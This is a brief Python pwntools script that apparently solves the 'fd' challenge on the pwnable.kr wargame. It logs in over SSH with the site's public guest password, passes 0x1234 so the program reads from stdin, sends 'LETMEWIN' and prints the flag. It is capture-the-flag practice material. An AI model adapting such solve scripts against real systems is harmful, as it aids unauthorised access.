from pwn import *


def main():
    server = ssh(user="fd", host="pwnable.kr", port=2222, password="guest")
    if not server.connected():
        return
    proc = server.process(argv=["./fd", f"{0x1234}"], executable="./fd")
    proc.sendline("LETMEWIN")
    lines = proc.recvall().decode("utf-8").strip().split("\n")
    flag = lines[-1]
    print(flag)

    server.close()


if __name__ == "__main__":
    main()
